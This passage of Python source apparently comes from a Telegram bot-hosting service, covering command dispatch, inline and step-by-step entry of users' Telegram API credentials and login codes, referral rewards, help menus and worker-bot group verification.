        # `!`-prefix commands (Telegram only auto-detects `/` commands, so
        # bang lines are matched here — must run BEFORE the generic text handler).
        app.add_handler(MessageHandler(filters.TEXT & filters.Regex(r"^!"),
                                       self._on_bang))
        app.add_handler(MessageHandler(
            filters.TEXT & ~filters.Regex(r"^!"),
            self._on_text))
        app.add_handler(CallbackQueryHandler(self._on_callback))
        # Inline mode: type @<bot> connect <apiid> <hash> <phone> in any chat,
        # tap the result — credentials reach the bot WITHOUT sending a message
        # (bypasses any client-side text-sending issues entirely).
        app.add_handler(InlineQueryHandler(self._on_inline_query))
        app.add_handler(ChosenInlineResultHandler(self._on_chosen_inline))
        # Handle bot being added to groups — trigger verification flow
        app.add_handler(ChatMemberHandler(self._on_my_chat_member, ChatMemberHandler.MY_CHAT_MEMBER))
        # diagnostic catch-all: logs ANY update that no handler matched
        app.add_handler(MessageHandler(filters.ALL, self._on_catchall))

    async def _on_catchall(self, update: Update,
                           context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id if update.effective_user else "?"
        what = "text" if update.message and update.message.text else \
            (update.message.chat.type if update.message else "update")
        logger.info("in[%s] UNMATCHED (%s): %s", uid, what,
                    (update.message.text or "").strip()[:24] if update.message
                    and update.message.text else "")
        if update.message:
            try:
                await update.message.reply_text(
                    self._fancy_text(
                        "❌ That message did not match anything.\n"
                        "Tap the button to see all available commands."),
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("📚 View Commands",
                                             callback_data="help_cmds")]]))
            except Exception:
                pass

    async def _on_my_chat_member(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle bot being added to groups — check if worker bot is present, auto-verify."""
        if not update.my_chat_member:
            return
        new_status = update.my_chat_member.new_chat_member.status
        if new_status not in ("member", "administrator"):
            return
        
        chat = update.my_chat_member.chat
        chat_id = chat.id
        chat_title = chat.title or str(chat_id)
        
        # Check if @Teamsupreme_bot (worker) is in this group — use numeric ID for PTB
        try:
            worker_username = getattr(config, 'SUPREME_AI_BOT_USERNAME', 'Teamsupreme_bot').lstrip('@')
            worker_id = None
            try:
                ids = getattr(config, 'SUPREME_NETWORK_IDS', []) or []
                if ids:
                    worker_id = int(str(ids[0]).strip())
            except Exception:
                worker_id = None
            if worker_id is None:
                try:
                    _chat = await context.bot.get_chat(f"@{worker_username}")
                    worker_id = _chat.id
                except Exception:
                    worker_id = None
            if worker_id is not None:
                m = await context.bot.get_chat_member(chat_id, worker_id)
                if str(m.status) in ("left", "kicked"):
                    logger.debug(f"Worker bot @{worker_username} not in group {chat_id}, skipping verification")
                    return
        except Exception as e:
            logger.debug(f"Worker bot check failed for group {chat_id}: {e}")
            return
        
        # Worker bot is present — verify with worker in background (per verified admin)
        try:
            import httpx
            worker_url = getattr(config, 'WORKER_VERIFY_URL', None) or os.getenv('WORKER_VERIFY_URL')
            worker_token = getattr(config, 'WORKER_VERIFY_TOKEN', None) or os.getenv('WORKER_VERIFY_TOKEN')
            verifier_id = str(getattr(update.my_chat_member.from_user, 'id', '') or '')
            if worker_url and worker_token:
                async with httpx.AsyncClient(timeout=5, follow_redirects=True) as client:
                    await client.post(
                        worker_url,
                        json={'group_id': str(chat_id), 'chat_title': chat_title, 'user_id': verifier_id},
                        headers={'X-Supreme-Token': worker_token}
                    )
                logger.info(f"Auto-verified group {chat_id} for user {verifier_id} with worker (worker bot present)")
        except Exception as e:
            logger.debug(f"Worker verification call failed: {e}")

    # ------------------------------------------------------------------ #
    # `!`-command dispatch + shared arg parsing
    # ------------------------------------------------------------------ #
    def _cmd_args(self, update: Update, context) -> list:
        """Arguments for /cmd (context.args) or !cmd (parsed from text)."""
        args = getattr(context, "args", None) or []
        if args:
            return list(args)
        text = (update.message.text or "").strip()
        if " " not in text:
            return []
        try:
            return [a for a in shlex.split(text.split(maxsplit=1)[1]) if a]
        except ValueError:
            return []

    def _log_text(self, update: Update, text: str, flow: LoginFlow | None = None):
        """Log every incoming DM without exposing auth secrets."""
        uid = update.effective_user.id
        self._capture_profile(update)
        chat = getattr(update, "effective_chat", None)
        chat = getattr(update, "effective_chat", None)
        cid = getattr(chat, "id", "?")
        ctype = getattr(chat, "type", "?")
        show = text.replace("\n", " ")

        if flow is not None:
            stage = getattr(flow, "stage", None)
            if stage in {"api_id", "api_hash", "phone", "otp", "2fa"}:
                show = f"[redacted:{stage}]"
        elif show and len(show) > 24:
            show = show[:24] + "..."

        logger.info("in[%s] %s/%s: %s", uid, ctype, cid,
                    show or "(non-text)")
        try:
            s = self.db.get_settings(uid)
            s["msg_count"] = s.get("msg_count", 0) + 1
            self.db.save_settings(uid, s)
        except Exception as e:
            logger.debug("msg_count update failed: %s",
                         sanitize(str(e))[:80])

    def _capture_profile(self, update: Update) -> None:
        """Store the user's username/first name so owner views can show them."""
        try:
            user = getattr(update, "effective_user", None)
            if user is None:
                return
            self.db.upsert_user(
                user.id,
                username=getattr(user, "username", None) or "",
                first_name=getattr(user, "full_name", None)
                or getattr(user, "first_name", None) or "")
        except Exception as e:
            logger.debug("profile upsert failed: %s",
                         sanitize(str(e))[:80])

    def _plain_command_name(self, text: str) -> str | None:
        """Return a command name for plain-text inputs, stripping `/`/`!` if present."""
        if not text:
            return None
        cleaned = text.strip()
        while cleaned.startswith(("/", "!")) and len(cleaned) > 1:
            cleaned = cleaned[1:].lstrip()
        if not cleaned:
            return None
        name = cleaned.split(maxsplit=1)[0].split("@")[0].lower()
        return name if name in _BANG_COMMANDS else None

    async def _dispatch_plain_text_command(self, update: Update,
                                           context: ContextTypes.DEFAULT_TYPE,
                                           text: str) -> bool:
        """Allow commands without a leading `/` or `!`.

        This keeps the bot usable in plain-text chats and during manual
        credential entry where users often paste values without slashes.
        """
        name = self._plain_command_name(text)
        if name is None:
            return False
        await getattr(self, _BANG_COMMANDS[name])(update, context)
        return True

    async def _on_bang(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        text = (update.message.text or "").strip()
        body = text[1:].strip()
        if not body:
            return
        self._log_text(update, text)
        name = body.split(maxsplit=1)[0].split("@")[0].lower()
        # Custom broadcast timing: first typed token is the duration.
        if update.effective_user.id in self._bcast_custom_wait \
                and name not in ("bcast_cancel", "cancel"):
            dur = _bcast_dur_secs(body)
            if dur >= 0:
                route = self._bcast_custom_wait.pop(
                    update.effective_user.id)
                self._bcast_wait[update.effective_user.id] = route
                self._bcast_wait_ts[update.effective_user.id] = time.time()
                self._bcast_wait_ttl[update.effective_user.id] = dur
                ttl_txt = f"**{_bcast_dur_label(dur)}**"
                await self._reply(
                    update,
                    f"⏱ Custom timing {ttl_txt} set. Please send the message "
                    "you want to broadcast.",
                    parse_mode="Markdown")
                return
            await self._reply(
                update,
                "❌ Invalid duration. Use `10min`, `2h`, `30s`, or `45`. "
                "Use `0` for no automatic deletion, then try again.",
                parse_mode="Markdown")
            return
        # While the owner is awaiting a broadcast message, ANY typed line
        # (even one starting with `!`) becomes the payload.
        if (update.effective_user.id in self._bcast_wait
                and name not in ("bcast_cancel", "cancel")):
            if await self._capture_broadcast(update, context, body):
                return
        # Awaiting a direct team message (dashboard ✉️) — capture it too.
        if (update.effective_user.id in self._umsg_target
                and name not in ("umsg_cancel", "cancel")):
            await self._deliver_team_message(update,
                                             self._umsg_target.pop(
                                                 update.effective_user.id),
                                             body)
            return
        handler_name = _BANG_COMMANDS.get(name)
        if not handler_name:
            # Mid-login: the user may have typed something like `!777777`
            # (e.g. pasting their API ID) — route it through the active
            # flow without the `!` prefix instead of a hard error.
            if update.effective_user.id in self.logins:
                original = update.message.text
                update.message.text = body
                try:
                    await self._on_text(update, context)
                finally:
                    update.message.text = original
                return
            # Unknown command: relay it to the user's own userbot so its
            # feature commands (!lock, !kick, !spam, ...) also work from
            # this chat, exactly like the classic hotlead bot.
            if await self._relay_to_userbot(update, text):
                return
            await self._reply(update,
                f"❓ Unknown command `{name}`.\n"
                "Tap the button for the command list.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("📚 View Commands",
                                         callback_data="help_cmds")]]))
            return
        await getattr(self, handler_name)(update, context)

    async def _relay_to_userbot(self, update: Update, text: str) -> bool:
        """Forward an unknown `!`/`/` command from the bot DM to the user's
        connected userbot. The userbot sees it as an outgoing message in this
        chat, runs the command, and replies here — the relayed copy is then
        deleted so only the user's original message + the reply remain."""
        if getattr(update.effective_chat, "type", None) != ChatType.PRIVATE:
            return False
        uid = update.effective_user.id
        inst = self.manager.get_instance(uid)
        client = getattr(inst, "client", None)
        if client is None:
            return False
        if inst.status in (STATUS_AUTH_REQUIRED, STATUS_ERROR, STATUS_STOPPED):
            return False
        chat_id = update.effective_chat.id
        try:
            sent = await client.send_message(chat_id, text)
            asyncio.create_task(self._relay_cleanup(client, chat_id, sent.id))
        except Exception as e:
            logger.debug("relay to userbot failed for %s: %s",
                         uid, sanitize(str(e))[:100])
            return False
        return True

    async def _relay_cleanup(self, client, chat_id: int, msg_id: int):
        """Delete the relayed command copy after the userbot handled it, so
        the user only sees their own message + the userbot's reply."""
        await asyncio.sleep(3)
        try:
            await client.delete_messages(chat_id, [msg_id])
        except Exception:
            pass

    # ------------------------------------------------------------------ #
    # inline mode: @<bot> connect <apiid> <hash> <phone>  /  @<bot> code <otp>
    # ------------------------------------------------------------------ #
    def _inline_parse(self, query: str):
        parts = query.strip().split()
        if not parts:
            return None
        cmd = parts[0].lower()
        rest = parts[1:]
        if cmd == "connect":
            if len(rest) >= 3:
                api_id_s, api_hash_s, phone_s = rest[0], rest[1], rest[2].replace(" ", "")
                if (API_ID_RE.fullmatch(api_id_s)
                        and API_HASH_RE.fullmatch(api_hash_s)
                        and PHONE_RE.fullmatch(phone_s)):
                    return ("connect", api_id_s, api_hash_s, phone_s)
            return ("connect_bad",)
        if cmd == "code" and rest:
            digits = "".join(ch for ch in " ".join(rest) if ch.isdigit())
            if len(digits) >= 4:
                return ("code", digits)
            return ("code_bad",)
        if cmd.isdigit() and len(cmd) >= 4:
            return ("code", cmd)
        return None

    async def _on_inline_query(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        parsed = self._inline_parse(update.inline_query.query)
        if parsed is None:
            await update.inline_query.answer([], cache_time=0)
            return
        kind = parsed[0]
        if kind == "connect":
            result = InlineQueryResultArticle(
                id="connect_ok",
                title="🔑 Connect this account",
                description="Tap to send your API credentials to the bot securely",
                input_message_content=InputTextMessageContent(
                    "✅ Credentials received — check the chat for the code."))
            await update.inline_query.answer([result], cache_time=0)
        elif kind == "connect_bad":
            result = InlineQueryResultArticle(
                id="connect_bad",
                title="❌ Format: @<bot> connect <apiid> <hash> <phone>",
                description="e.g. @bot connect 1234567 abcdef...0123 +91XXXXXXXXXX",
                input_message_content=InputTextMessageContent(
                    "❌ Invalid connect format. Try again."))
            await update.inline_query.answer([result], cache_time=0)
        elif kind == "code":
            result = InlineQueryResultArticle(
                id="code_ok",
                title=f"📲 Send login code {parsed[1]}",
                description="Tap to submit this OTP code to the bot",
                input_message_content=InputTextMessageContent(
                    "✅ Code received — check the chat."))
            await update.inline_query.answer([result], cache_time=0)
        else:  # code_bad
            result = InlineQueryResultArticle(
                id="code_bad",
                title="❌ Code looks too short (4+ digits)",
                description="e.g. @bot code 12345",
                input_message_content=InputTextMessageContent(
                    "❌ Code is too short. Try again."))
            await update.inline_query.answer([result], cache_time=0)

    async def _on_chosen_inline(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = update.chosen_inline_result.from_user.id
        parsed = self._inline_parse(update.chosen_inline_result.query)
        if parsed is None:
            return
        logger.info("in[%s] inline: %s", uid,
                    update.chosen_inline_result.query.replace("\n", " ")[:40])
        kind = parsed[0]
        if kind == "connect":
            api_id_s, api_hash_s, phone_s = parsed[1], parsed[2], parsed[3]
            allowed, reason = can_use_bot(self.db, uid)
            if not allowed:
                await self._reply(update, f"❌ Access denied ({reason}).")
                return
            if not is_platform_owner(self.db, uid) \
                    and tier(self.db, uid) == TIER_NONE:
                self.pending_gate[uid] = "connect"
                await self._trial_offer(update, uid, "connect")
                return
            inst = self.manager.get_instance(uid)
            if inst and inst.status not in (STATUS_AUTH_REQUIRED, STATUS_ERROR,
                                            STATUS_STOPPED):
                await self._reply(update,
                    "⚠️ Your account is already connected on this platform.\n"
                    "Stop it first to reconnect.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("🛑 Stop Bot",
                                             callback_data="stop",
                                             style="danger")]]))
                return
            if uid not in self.tos_agreed:
                await self._reply(update,
                    "📋 Please accept the **Terms and Conditions** first, "
                    "then tap the button to connect.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("📋 Accept Terms & Connect",
                                             callback_data="connect",
                                             style="success")]]))
                return
            if uid in self.logins:
                await self._reply(update,
                    "⚠️ You already have a login in progress — finish it "
                    "in the bot chat, or cancel it here.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        self._resend_btn(), self._cancel_btn()]]))
                return
            flow = LoginFlow(uid, uid)
            flow.origin = "inline"
            flow.api_id = int(api_id_s)
            flow.api_hash = api_hash_s
            flow.phone = phone_s
            flow.stage = "phone"
            self.logins[uid] = flow
            await self._stage_phone(update, flow, phone_s)
        elif kind == "code":
            digits = parsed[1]
            flow = self.logins.get(uid)
            if not flow:
                await self._reply(update,
                    "❌ No active login. Tap the button to start a fresh one.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
                return
            if flow.stage != "otp":
                await self._reply(update,
                    "⚠️ No code is pending right now — finish the steps in "
                    "the bot chat first, or cancel this login here.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        self._resend_btn(), self._cancel_btn()]]))
                return
            await self._stage_otp(update, flow, digits)

    async def _on_error(self, update: object, context: ContextTypes.DEFAULT_TYPE):
        err = context.error
        logger.error("mgmt bot error: %s", sanitize(str(err))[:300])

    async def _sweep_loop(self):
        while True:
            try:
                await asyncio.sleep(60)
            except asyncio.CancelledError:
                raise
            now = time.time()
            for uid, flow in list(self.logins.items()):
                if now - flow.created_at > LOGIN_TTL:
                    await self._clear_login(uid)
                    try:
                        await self.notify(uid,
                            "⏰ Your login session has expired. "
                            "Send !connect to try again.")
                    except Exception:
                        pass
            await self._send_expiry_reminders()

    async def _send_expiry_reminders(self):
        """Remind users near expiry and explain referral-based extensions."""
        for uid in self.db.all_user_ids():
            if is_owner(uid):
                continue
            current = tier(self.db, uid)
            if current not in (TIER_TRIAL, TIER_PREMIUM):
                continue
            left = (trial_days_left(self.db, uid) if current == TIER_TRIAL
                    else premium_days_left(self.db, uid))
            if left is None or left not in (3, 1, 0):
                continue
            settings = self.db.get_settings(uid)
            key = f"expiry_reminder:{current}:{left}"
            if settings.get(key):
                continue
            settings[key] = int(time.time())
            self.db.save_settings(uid, settings)
            plan = "free trial" if current == TIER_TRIAL else "premium"
            await self.notify(
                uid,
                f"⏳ Your {plan} ends {'today' if left == 0 else f'in {left} day(s)'}.\n\n"
                "You can extend access through referrals: use `/ref`, share "
                "your personal link, and ask people to start the bot and "
                "connect a userbot through it. The referral counts after "
                "the userbot account is connected.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("🎁 Open Referral",
                                         callback_data="ref"),
                    InlineKeyboardButton("🏠 Home", callback_data="home")]]))

    # ------------------------------------------------------------------ #
    # commands
    # ------------------------------------------------------------------ #
    async def _cmd_start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = self._user_id(update)
        self._capture_profile(update)
        allowed, reason = can_use_bot(self.db, uid)
        if not allowed:
            if reason == "restricted":
                kb = InlineKeyboardMarkup([[
                    InlineKeyboardButton("⚖️ Appeal ban",
                                         callback_data="appeal")]])
                await self._reply(update,
                    "🚫 **You have been banned** from SUPREME HOSTING\n\n"
                    "Your access has been revoked — hosted bots and userbots "
                    "will be stopped.\n\n"
                    "If you believe this is a mistake, tap the button below "
                    "and tell us why you should not be banned — it reaches "
                    "the admin team instantly.",
                    parse_mode="Markdown", reply_markup=kb)
            else:
                await self._reply(update, f"❌ Access denied ({reason}).")
            return
        try:
            self.db.record_start(uid)
        except Exception:
            pass
        try:
            if context is not None and getattr(context, "args", None):
                for arg in list(context.args or []):
                    await self._handle_ref_arg(uid, arg)
        except Exception:
            pass
        rows = [
            [InlineKeyboardButton("🦢 Userbot Hosting", callback_data="ub_host",
                                  style="primary"),
             InlineKeyboardButton("🧬 Bot Hosting", callback_data="bot_host")],
            [InlineKeyboardButton("🤖 My Bots", callback_data="mybots",
                                  style="primary"),
             InlineKeyboardButton("📜 Help", callback_data="help"),
             InlineKeyboardButton("⭐ Premium", callback_data="premium")],
            [InlineKeyboardButton("🎁 Referral Rewards", callback_data="ref")],
        ]
        if self._account_owner_for(uid) is not None:
            rows.append([InlineKeyboardButton(
                "❤️ Account Health", callback_data="dash_health"),
                InlineKeyboardButton("📊 My Dashboard", callback_data="status")])
        if self._is_owner_admin(uid):
            rows.append([InlineKeyboardButton(
                "🛠️ Admin Panel", callback_data="admin_panel")])
        kb = InlineKeyboardMarkup(rows)
        await self._reply(update,
            "🦢 " + font3("SUPREME HOSTING") + "\n\n"
            "Welcome! One platform hosts **both** of these for you, 24/7:\n\n"
            "• 🦢 **Userbot Hosting** — connect your Telegram account "
            "and automate it from here.\n"
            "• 🧬 **Bot Hosting** — give us your bot's token and we host "
            "your bot for you.\n\n"
            "**What would you like to do?**",
            parse_mode="Markdown", reply_markup=kb)

    # ---------------- referral system ----------------
    async def _bot_username_cached(self):
        """Resolve the current management-bot username for referral links."""
        try:
            bot = self._initialized_bot()
            me = await bot.get_me() if bot is not None else None
            if me is not None and getattr(me, "username", None):
                self._bot_username = me.username
                return self._bot_username
        except Exception:
            pass
        return None

    async def _handle_ref_arg(self, uid: int, arg: str):
        """Store a referral until this user actually connects a userbot."""
        arg = (arg or "").strip()
        if not arg.startswith("ref_"):
            return
        ref_raw = arg[4:].strip()
        if not ref_raw.lstrip("-").isdigit():
            return
        ref = int(ref_raw)
        if ref == uid:
            return
        get_settings = getattr(self.db, "get_settings", None)
        save_settings = getattr(self.db, "save_settings", None)
        if get_settings is None or save_settings is None:
            return
        settings = get_settings(uid)
        settings["pending_referrer_id"] = ref
        save_settings(uid, settings)
        if self._account_owner_for(uid) is not None:
            await self._credit_pending_referral(uid)

    async def _credit_pending_referral(self, uid: int):
        get_settings = getattr(self.db, "get_settings", None)
        save_settings = getattr(self.db, "save_settings", None)
        if get_settings is None or save_settings is None:
            return
        settings = get_settings(uid)
        ref = settings.pop("pending_referrer_id", None)
        if not isinstance(ref, int) or ref == uid:
            self.db.save_settings(uid, settings)
            return
        self.db.save_settings(uid, settings)
        if not self.db.record_referral(ref, uid):
            return
        res = credit_referral(self.db, ref)
        try:
            self.db.audit(ref, "referral", str(uid),
                          {"reward": res["credited"], "total": res["total"]})
        except Exception:
            pass
        bot = self._initialized_bot()
        if res.get("note") and bot is not None:
            try:
                await bot.send_message(
                    ref, "🎁 **Referral alert!**\n\n" + res["note"],
                    parse_mode="Markdown")
            except Exception:
                pass
        if res.get("newcomer"):
            try:
                if bot is not None:
                    await bot.send_message(uid, "👋 " + res["newcomer"])
            except Exception:
                pass

    async def _cmd_ref(self, update: Update, context):
        uid = self._user_id(update)
        uname = await self._bot_username_cached()
        if not uname:
            await self._reply(update,
                              "❌ Bot username not resolved yet — try again shortly.",
                              parse_mode="Markdown")
            return
        link = f"https://t.me/{uname}?start=ref_{uid}"
        total = self.db.referral_total(uid)
        pending = self.db.premium_ref_pending(uid)
        bonus_h = int(self.db.trial_bonus_seconds(uid or 0)) // 3600
        t = tier(self.db, uid)
        text = ("🎁 **YOUR REFERRAL LINK**\n\n"
                f"`{link}`\n\n"
                "When someone opens this link and connects a userbot account, "
                "the referral is credited:\n"
                "• 🟢 **Free Trial** → every referral adds **+12 hours**\n"
                "• ⭐ **Premium** → **2 referrals add +1 day premium**\n\n"
                f"📊 **Total referrals: {total}**\n")
        if t == TIER_PREMIUM:
            text += f"⏳ Premium reward progress: **{pending}/2** → next +1 day\n"
        elif t == TIER_TRIAL:
            left = trial_days_left(self.db, uid)
            text += (f"🕒 Trial left: **{left}d** "
                     f"(includes {bonus_h}h referral bonus)\n")
        text += ("\nShare this link with someone new. They must start the bot "
                 "and connect a userbot account for the referral to count. 🤝")
        await self._reply(
            update, text, parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("🏠 Home", callback_data="home")]]))

    async def _send_userbot_welcome(self, update: Update, uid: int,
                                    chat_id: int):
        owner = self._account_owner_for(uid)
        connected = owner is not None
        status_line = "Connected" if connected else "Not Connected"
        if connected:
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("📊 Status", callback_data="status"),
                 InlineKeyboardButton("⏹ Stop", callback_data="stop",
                                      style="danger"),
                 InlineKeyboardButton("🔄 Re-Start", callback_data="restart",
                                      style="success")],
                [InlineKeyboardButton("Help", callback_data="help"),
                 InlineKeyboardButton("🏠 Home", callback_data="home")],
            ])
        else:
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("Connect", callback_data="connect"),
                 InlineKeyboardButton("Help", callback_data="help"),
                 InlineKeyboardButton("⭐ Premium", callback_data="premium")],
                [InlineKeyboardButton("🧬 Host a Bot instead", callback_data="bot_host"),
                 InlineKeyboardButton("🏠 Home", callback_data="home")],
            ])
        msg = getattr(update, "effective_message", None)
        if msg is None and getattr(update, "callback_query", None):
            msg = update.callback_query.message
        if msg is None:
            return
        await msg.reply_text(
            self._fancy_text(
                "SUPREME USERBOT\n\n"
                "Welcome! Connect your Telegram account with our highly advanced "
                "userbot and enjoy 24/7 automation, hosted securely on our servers.\n\n"
                f"**Your Account Status:** {status_line}\n\n"
                "Use `!help` to explore all available commands."),
            parse_mode="Markdown", reply_markup=kb)

    def _commands_text(self, uid: int) -> str:
        """Full command reference (user + premium + owner-if-admin)."""
        lines = [f"📜 {font3('COMMANDS')} — tap any line to copy it:", ""]
        lines.append("🔹 **General**")
        lines += [f"`!{name}` — {desc}" for name, desc in HELP_USER]
        lines.append("")
        lines.append("⭐ **Premium**")
        lines += [f"`!{name}` — {desc}" for name, desc in HELP_PREMIUM]
        lines.append("")
        if self._is_owner_admin(uid):
            lines.append("🔐 **Owner**")
            lines += [f"`!{name}` — {desc}" for name, desc in HELP_OWNER]
            lines.append("")
        return "\n".join(lines)

    async def _cmd_help(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        is_admin = self._is_owner_admin(uid)
        args = self._cmd_args(update, context)
        section = args[0].lower() if args else ""
        if section not in ("", "user", "owner", "all"):
            await self._reply(update,
                "Usage: `!help [user|owner|all]`", parse_mode="Markdown")
            return
        if section == "owner" and not is_admin:
            await self._reply(update, "🔐 Owner only.")
            return
        if section == "all":
            await self._reply(update, self._quote_html(self._commands_text(uid)),
                              parse_mode="HTML")
            return
        lines = [f"📜 {font3('COMMANDS')} — tap any line to copy it:", ""]
        if section in ("", "user"):
            lines.append("🔹 **General**")
            lines += [f"`!{name}` — {desc}" for name, desc in HELP_USER]
            lines.append("")
            lines.append("⭐ **Premium**")
            lines += [f"`!{name}` — {desc}" for name, desc in HELP_PREMIUM]
            lines.append("")
        if section == "owner" or (not section and is_admin):
            lines.append("🔐 **Owner**")
            lines += [f"`!{name}` — {desc}" for name, desc in HELP_OWNER]
            lines.append("")
        lines.append("Send `!help user` / `!help all` for a section."
                     if not is_admin else "Send `!help user|owner|all` for a section.")
        await self._reply(update, self._quote_html("\n".join(lines)),
                          parse_mode="HTML")

    async def _cmd_connect(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        self._log_text(update, "/connect")
        allowed, reason = can_use_bot(self.db, uid)
        if not allowed:
            await self._reply(update, f"❌ Access denied ({reason}).")
            return
        inst = self.manager.get_instance(uid)
        if inst and inst.status not in (STATUS_AUTH_REQUIRED, STATUS_ERROR,
                                        STATUS_STOPPED):
            await self._reply(update,
                "⚠️ Your account is already connected on this platform.\n"
                "To reconnect, stop your userbot first (your session will "
                "be kept).",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("⏹️ Stop my userbot",
                                          callback_data="dash_stop",
                                          style="danger"),
                     InlineKeyboardButton("📊 My Dashboard",
                                          callback_data="status")],
                    [InlineKeyboardButton("🏠 Home", callback_data="home")],
                ]))
            return
        if uid not in self.tos_agreed:
            await self._ask_tos(update, uid)
            return

        # Advanced mode: `!connect <api_id> <api_hash> <phone>` jumps straight
        # to the OTP stage — no step-by-step prompts needed.
        args = self._cmd_args(update, context)
        if len(args) >= 3:
            api_id_s, api_hash_s, phone_s = args[0], args[1], args[2].replace(" ", "")
            if (API_ID_RE.fullmatch(api_id_s) and API_HASH_RE.fullmatch(api_hash_s)
                    and PHONE_RE.fullmatch(phone_s)):
                await self._clear_login(uid)
                flow = LoginFlow(uid, update.effective_chat.id)
                flow.api_id = int(api_id_s)
                flow.api_hash = api_hash_s
                flow.phone = phone_s
                flow.stage = "phone"
                self.logins[uid] = flow
                await self._stage_phone(update, flow, phone_s)
                return
            await self._reply(update,
                "❌ Usage: `!connect <api_id> <api_hash> <phone>`\n"
                "Alternatively, send just `!connect` for the guided setup.",
                parse_mode="Markdown")
            return
        await self._begin_login(update, uid, update.effective_chat.id)

    async def _cmd_connectos(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Check if this group is connected to @Teamsupreme_bot (worker)."""
        uid = update.effective_user.id
        chat = update.effective_chat
        self._log_text(update, "/connectos")
        
        # Permission check: only management bot owner/admin/sudo
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ **Unauthorized**\nOnly the bot owner or admin/sudo can use this command.")
            return
        
        # Only works in groups
        if chat.type == "private":
            await self._reply(update, "❌ This command only works in groups.")
            return
        
        # Check if worker bot is in this group — use numeric ID, don't fail hard
        worker_username = getattr(config, 'SUPREME_AI_BOT_USERNAME', 'Teamsupreme_bot').lstrip('@')
        worker_id = None
        try:
            ids = getattr(config, 'SUPREME_NETWORK_IDS', []) or []
            if ids:
                worker_id = int(str(ids[0]).strip())
        except Exception:
            worker_id = None
        if worker_id is None:
            try:
                _chat = await context.bot.get_chat(f"@{worker_username}")
                worker_id = _chat.id
            except Exception:
                worker_id = None
        if worker_id is not None:
            try:
                m = await context.bot.get_chat_member(chat.id, worker_id)
                if str(m.status) in ("left", "kicked"):
                    await self._reply(update,
                        f"❌ **Not Connected**\n\n"
                        f"@{worker_username} is **not** in this group.\n"
                        f"Add the bot first, then it will auto-verify.",
                        parse_mode="Markdown")
                    return
            except Exception:
                pass  # proceed to API check even if member check fails
        
        # Worker bot is present - check connection status via worker API
        worker_url = getattr(config, 'WORKER_VERIFY_URL', None) or os.getenv('WORKER_VERIFY_URL')
        worker_token = getattr(config, 'WORKER_VERIFY_TOKEN', None) or os.getenv('WORKER_VERIFY_TOKEN')
        
        if not worker_url or not worker_token:
            await self._reply(update,
                f"⚠️ **Worker Bot Present**\n\n"
                f"@{worker_username} is in this group, but worker API not configured.\n"
                f"Cannot check connection status.",
                parse_mode="Markdown")
            return
        
        try:
            import httpx
            async with httpx.AsyncClient(timeout=5, follow_redirects=True) as client:
                url = worker_url.replace('verify-join', 'connectos').rstrip('/')
                resp = await client.get(
                    url,
                    params={'group_id': str(chat.id)},
                    headers={'X-Supreme-Token': worker_token}
                )
                if resp.status_code == 200:
                    data = resp.json()
                    connected = data.get('connected', False)
                    if connected:
                        connected_at = data.get('connected_at', 0)
                        from datetime import datetime
                        dt = datetime.fromtimestamp(connected_at).strftime('%Y-%m-%d %H:%M:%S') if connected_at else 'Unknown'
                        await self._reply(update,
                            f"✅ **Connected**\n\n"
                            f"Group: `{chat.title or chat.id}`\n"
                            f"Worker: @{worker_username}\n"
                            f"Connected: {dt}",
                            parse_mode="Markdown")
                    else:
                        kb = InlineKeyboardMarkup([[
                            InlineKeyboardButton("✅ Connect Now",
                                                 callback_data=f"connectos:{chat.id}",
                                                 style="success")
                        ]])
                        await self._reply(update,
                            f"⏳ **Worker Present, Not Connected**\n\n"
                            f"@{worker_username} is in this group but connection not verified.\n"
                            f"Tap **Connect Now** to verify in background — auto-verify also works on next join.",
                            parse_mode="Markdown", reply_markup=kb)
                else:
                    await self._reply(update,
                        f"❌ **API Error**\n\n"
                        f"Worker returned: {resp.status_code}",
                        parse_mode="Markdown")
        except Exception as e:
            await self._reply(update,
                f"❌ **Request Failed**\n\n"
                f"Could not reach worker: `{e}`",
                parse_mode="Markdown")

    async def _ask_tos(self, update: Update, uid: int):
        kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("✅ Yes", callback_data="tos_yes",
                                 style="success"),
            InlineKeyboardButton("❌ No", callback_data="tos_no",
                                 style="danger"),
        ]])
        text = ("📋 " + font3("TERMS & CONDITIONS") + "\n\n"
                "Before connecting your account, please review and accept "
                "our <a href=\"" + TERMS_URL + "\">Terms and Conditions</a>. "
                "Do you agree?")
        await self._reply(update, text, parse_mode="HTML", reply_markup=kb)

    async def _begin_login(self, update: Update, uid: int, chat_id: int):
        """Create the per-user login flow and prompt for API ID.

        Never silently overwrites an in-progress flow: two concurrent
        code requests for the same account would invalidate each other
        (Telegram marks shared/reused codes as insecure logins).
        """
        if not is_platform_owner(self.db, uid) \
                and tier(self.db, uid) == TIER_NONE:
            self.pending_gate[uid] = "connect"
            await self._trial_offer(update, uid, "connect")
            return
        existing = self.logins.get(uid)
        if existing is not None:
            if existing.stage == "otp":
                await self._reply(update,
                    "⚠️ You already have a login in progress — Telegram has "
